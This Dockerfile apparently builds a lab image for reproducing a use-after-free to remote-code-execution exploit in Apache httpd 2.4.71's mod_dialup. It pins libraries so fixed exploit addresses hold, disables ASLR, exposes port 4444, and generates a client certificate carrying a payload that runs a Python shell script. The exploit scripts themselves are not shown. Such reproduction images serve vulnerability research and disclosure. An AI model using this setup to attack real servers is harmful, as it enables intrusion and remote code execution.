# syntax=docker/dockerfile:1
# Reproduction image for the stock mod_dialup SUSPENDED-request UAF -> RCE.
#
# Base + libc/libssl are pinned to the versions of the verified exploit image:
# the PoC uses fixed addresses (libc base and the client-cert payload copy),
# which are stable only with ASLR disabled (setarch -R) and this exact build.
FROM debian:12@sha256:268fb24c39bca92d326dd83ea3abebe4a3f7751c804ffef23bb6d857dd343ff8

ENV DEBIAN_FRONTEND=noninteractive \
    MALLOC_ARENA_MAX=1

RUN apt-get update && apt-get install -y --no-install-recommends \
        build-essential ca-certificates curl pkg-config \
        libc6=2.36-9+deb12u15 libc-bin=2.36-9+deb12u15 \
        libc6-dev=2.36-9+deb12u15 \
        libssl3=3.0.22-1~deb12u2 libssl-dev=3.0.22-1~deb12u2 \
        openssl=3.0.22-1~deb12u2 \
        libpcre2-dev=10.42-1+deb12u2 libpcre2-8-0=10.42-1+deb12u2 \
        libexpat1=2.5.0-1+deb12u5 libexpat1-dev=2.5.0-1+deb12u5 \
        zlib1g=1:1.2.13.dfsg-1+deb12u1 zlib1g-dev=1:1.2.13.dfsg-1+deb12u1 \
        libnghttp2-dev=1.52.0-1+deb12u3 libnghttp2-14=1.52.0-1+deb12u3 \
        python3 python3-h2 gdb \
    && rm -rf /var/lib/apt/lists/*

WORKDIR /usr/src
COPY poc/apr_alog_patch.py poc/mod_dialup_probe.c /tmp/poc-src/

# APR 1.7.5 with the lab's allocation-logging patch.  The logging is inert
# without APR_ALOG_DIR, but keeping the same API/build preserves the layout.
RUN set -eux; \
    curl -fsSLo apr-1.7.5.tar.gz \
        https://archive.apache.org/dist/apr/apr-1.7.5.tar.gz; \
    echo "3375fa365d67bcf945e52b52cba07abea57ef530f40b281ffbe977a9251361db  apr-1.7.5.tar.gz" \
        | sha256sum -c -; \
    tar xzf apr-1.7.5.tar.gz; \
    python3 /tmp/poc-src/apr_alog_patch.py \
        /usr/src/apr-1.7.5/memory/unix/apr_pools.c; \
    cd apr-1.7.5; \
    CFLAGS="-O1 -g -fno-omit-frame-pointer" \
        ./configure --prefix=/opt/apr-alog --disable-static; \
    make -j"$(nproc)"; \
    make install

RUN set -eux; \
    curl -fsSLo apr-util-1.6.3.tar.gz \
        https://archive.apache.org/dist/apr/apr-util-1.6.3.tar.gz; \
    echo "2b74d8932703826862ca305b094eef2983c27b39d5c9414442e9976a9acf1983  apr-util-1.6.3.tar.gz" \
        | sha256sum -c -; \
    tar xzf apr-util-1.6.3.tar.gz; \
    cd apr-util-1.6.3; \
    CFLAGS="-O1 -g -fno-omit-frame-pointer" \
        ./configure --prefix=/opt/apr-util-alog --with-apr=/opt/apr-alog \
        --without-sqlite3 --without-gdbm --without-ldap --without-mysql \
        --without-pgsql --without-odbc --without-oracle --without-freetds; \
    make -j"$(nproc)"; \
    make install

# httpd 2.4.71 (last vulnerable release).  Same configure flags and install
# paths as the verified lab build; /out is copied to /opt/httpd-nommap so the
# -d/ServerRoot path is identical.
RUN set -eux; \
    curl -fsSLo httpd-2.4.71.tar.gz \
        https://archive.apache.org/dist/httpd/httpd-2.4.71.tar.gz; \
    echo "6b0433674ded858d2ac01e95345935ce127d5d287471762f0a7f10f4969cbfe8  httpd-2.4.71.tar.gz" \
        | sha256sum -c -; \
    tar xzf httpd-2.4.71.tar.gz; \
    cd httpd-2.4.71; \
    CFLAGS="-O1 -g -fno-omit-frame-pointer" \
    LDFLAGS="-Wl,-rpath,/opt/apr-alog/lib -Wl,-rpath,/opt/apr-util-alog/lib" \
        ./configure --prefix=/out \
        --with-apr=/opt/apr-alog --with-apr-util=/opt/apr-util-alog \
        --with-mpm=event --enable-mpms-shared=all \
        --enable-mods-shared=most --enable-ssl --enable-http2 --enable-cgi \
        --with-ssl=/usr; \
    make -j"$(nproc)"; \
    make install; \
    cp -a /out /opt/httpd-nommap

# Probe module: stock modules/test/mod_dialup.c plus the lab's stderr prints.
RUN set -eux; \
    cd /tmp; \
    /opt/httpd-nommap/bin/apxs -c -o mod_dialup_probe.so \
        /tmp/poc-src/mod_dialup_probe.c; \
    cp /tmp/.libs/mod_dialup_probe.so \
        /opt/httpd-nommap/modules/mod_dialup_probe.so

COPY config/httpd.conf /etc/httpd/httpd.conf
COPY www/ /srv/www/
COPY poc/gen_payload.py poc/poc.py poc/shell.py /tmp/poc-src/
# Fixed lab TLS material: reproducible cert/key sizes keep the heap layout
# (and therefore the payload-copy address) stable across rebuilds.
COPY tls/ca.key tls/ca.crt tls/server.key tls/server.crt /etc/httpd/tls/
COPY tls/c4.key /opt/poc/certs/c4.key

# TLS material, the RCE client certificate (payload in a custom extension),
# and the static throttled file.
RUN set -eux; \
    mkdir -p /srv/www /opt/poc/certs /etc/httpd/tls /tmp/cert; \
    yes A | head -c 8192 > /srv/www/slow.txt; \
    chmod 644 /srv/www/slow.txt; \
    python3 /tmp/poc-src/gen_payload.py --outdir /tmp/cert \
        --base 0x5555557da8f4 \
        --cmd "/usr/bin/python3 /opt/poc/shell.py"; \
    openssl req -new -key /opt/poc/certs/c4.key -out /tmp/cert/c4.csr \
        -subj "/CN=client4.lab"; \
    openssl x509 -req -in /tmp/cert/c4.csr \
        -CA /etc/httpd/tls/ca.crt -CAkey /etc/httpd/tls/ca.key \
        -set_serial 0x1002 -out /opt/poc/certs/c4.crt -days 3650 \
        -extfile /tmp/cert/c4.ext; \
    chmod 600 /etc/httpd/tls/server.key /opt/poc/certs/c4.key; \
    rm -f /etc/httpd/tls/ca.key; \
    cp /tmp/poc-src/poc.py /opt/poc/poc.py; \
    cp /tmp/poc-src/shell.py /opt/poc/shell.py

RUN getent group www-data >/dev/null || groupadd -g 33 www-data; \
    getent passwd www-data >/dev/null || \
        useradd -u 33 -g 33 -r -s /usr/sbin/nologin www-data

# Drop build trees/sources; the runtime only needs installed prefixes.
RUN rm -rf /usr/src/apr-1.7.5 /usr/src/apr-util-1.6.3 \
    /usr/src/httpd-2.4.71 /usr/src/*.tar.gz /tmp/poc-src /tmp/cert

EXPOSE 8443 4444

# ASLR must be off for the fixed payload/libc addresses.  This needs
# --security-opt seccomp=unconfined (see run.sh).
CMD ["/usr/bin/setarch", "x86_64", "-R", \
     "/opt/httpd-nommap/bin/httpd", "-X", "-D", "FOREGROUND", \
     "-d", "/opt/httpd-nommap", "-f", "/etc/httpd/httpd.conf"]
